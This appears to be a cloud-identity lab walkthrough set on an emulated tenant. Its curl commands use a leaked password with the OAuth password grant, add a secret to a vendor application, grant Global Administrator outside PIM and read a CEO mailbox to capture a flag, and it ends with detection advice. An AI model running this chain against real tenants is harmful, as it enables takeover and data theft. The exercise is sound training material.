# Cloud Identity Path: ROPC Sign-In, App Secrets, and Global Administrator

**Track:** Identity · **Level:** 2 · **Time:** 75 minutes · **Difficulty:** advanced

## Scenario

Trailline's identity team keeps an after-hours support runbook for the helpdesk
script. The runbook includes a service password that signs in to the directory
through the OAuth password grant (ROPC). The helpdesk account holds the
Application Administrator and Privileged Role Administrator roles, and role
assignments are not routed through Privileged Identity Management.

You are reviewing the directory and audit logs from a suspected compromise.
Starting from the leaked runbook, obtain a token, create a test application,
add a credential to the vendor backup connector, grant Global Administrator
outside PIM, and read the executive mailbox to recover the assessment token.
Then write the incident timeline and the detections the security team should
deploy.

This is a safe, simulated target. The directory and mailbox are emulated in
the lab container with fictional training data.

## Your objectives

- Find a password exposed in a support runbook and obtain a token through the
  OAuth password grant.
- Create an application and add a client secret to an existing vendor
  application.
- Grant Global Administrator outside Privileged Identity Management and read an
  executive mailbox.
- Explain why password-only sign-in and out-of-PIM role assignment bypass MFA
  and approval controls.
- Write detection queries for ROPC sign-ins, credential additions, and non-PIM
  role assignments.

## Background and approach

The OAuth 2.0 Resource Owner Password Credentials (ROPC) grant lets a client
send a username and password directly to the token endpoint. It bypasses
interactive sign-in and, when the tenant allows it, skips MFA. A password in a
runbook plus an allowed ROPC grant is enough to get a token for a privileged
support account.

Once the account can create applications or add secrets, the attacker can
persist outside the user session. A Global Administrator assignment made
directly through the role-assignment API, rather than through PIM activation,
grants permanent tenant-wide rights without approval or expiry.

The lab exposes one host on port 8080 emulating the token endpoint, a small
Graph-style directory API, the role-assignment endpoint, an executive mailbox
endpoint, a leaked runbook page, and an incident log.

## Walkthrough

### Step 1: Read the leaked runbook

Open `http://entra-admin.lab:8080/support/runbook`. It contains the helpdesk
username, password, and the client id the script uses.

### Step 2: Obtain a token with the password grant

URL-encode the `#` in the password as `%23`:

```bash
curl -s -X POST \
  -d 'grant_type=password&client_id=04b07795-8ddb-461b-a2bf-1ab1b7b34d8d&username=helpdesk.temp&password=Helpdesk%232026&scope=https://graph.microsoft.com/.default' \
  http://entra-admin.lab:8080/oauth2/token
```

Copy the `access_token`. Confirm `/graph/users` returns `401` without it and
`200` with `Authorization: Bearer <token>`.

### Step 3: Create an application and add a secret

```bash
curl -s -X POST -H 'Authorization: Bearer <token>' \
  --data-urlencode 'displayName=pentest-i200-test' \
  http://entra-admin.lab:8080/graph/applications

curl -s -X POST -H 'Authorization: Bearer <token>' \
  http://entra-admin.lab:8080/graph/applications/a79f1031-ecdd-40a2-a2b6-ee49af3f20bd/addPassword
```

The first call returns the new application id. The second adds a credential
(`pentest-i251`) to the existing vendor backup connector.

### Step 4: Grant Global Administrator outside PIM

```bash
curl -s -X POST -H 'Authorization: Bearer <token>' \
  --data-urlencode 'principal=helpdesk.temp' \
  --data-urlencode 'role=Global Administrator' \
  http://entra-admin.lab:8080/graph/roleManagement/directory/roleAssignments
```

The response shows `"activatedViaPIM": false`.

### Step 5: Read the executive mailbox and review the audit log

```bash
curl -s -H 'Authorization: Bearer <token>' \
  http://entra-admin.lab:8080/admin/mailboxes/ceo/messages

curl -s http://entra-admin.lab:8080/logs/incident
```

The mailbox response contains the assessment token (`OCR{...}`). The incident
log shows the application creation, credential addition, password-grant
sign-in with MFA not satisfied, and the role assignment recorded as outside
PIM.

## Defensive takeaways and detection

- **Require MFA for everyone:** block password-only sign-in (ROPC) with
  Conditional Access and require MFA for interactive and support accounts,
  especially privileged ones. Remove passwords from runbooks and use managed
  identities or workload identity federation for automation.
- **Enforce PIM:** make Global Administrator and other privileged roles
  eligible, eligible-only through PIM with approval, justification, and time
  limits. Alert on any privileged role assignment made outside PIM.
- **Control application credentials:** restrict who can create applications
  and add secrets, require application owners and reviews, and rotate or
  federate credentials instead of storing long-lived secrets.
- **Detect the pattern:** alert on successful password-grant sign-ins where MFA
  was not satisfied; on `Add service principal credentials` and application
  creation by non-automation accounts; on outside-PIM Global Administrator
  assignments; and on `MailItemsAccessed` from new or unexpected applications.

## Report questions

1. Which leaked credential and grant type produced the first token without MFA?
2. How did adding a secret to an existing application change what the attacker
   could reach?
3. What does the evidence not prove about which mailboxes or applications were
   accessed?
4. Which two Entra controls would have blocked the path before the mailbox
   read?
5. What sign-in and audit log signals would you record before escalating?

## Submit the flag

Enter the `OCR{...}` value recovered from the executive mailbox into the
exercise flag box, and submit your timeline plus one rule for password-grant
sign-ins that skip MFA and one for Global Administrator assignments outside
PIM.
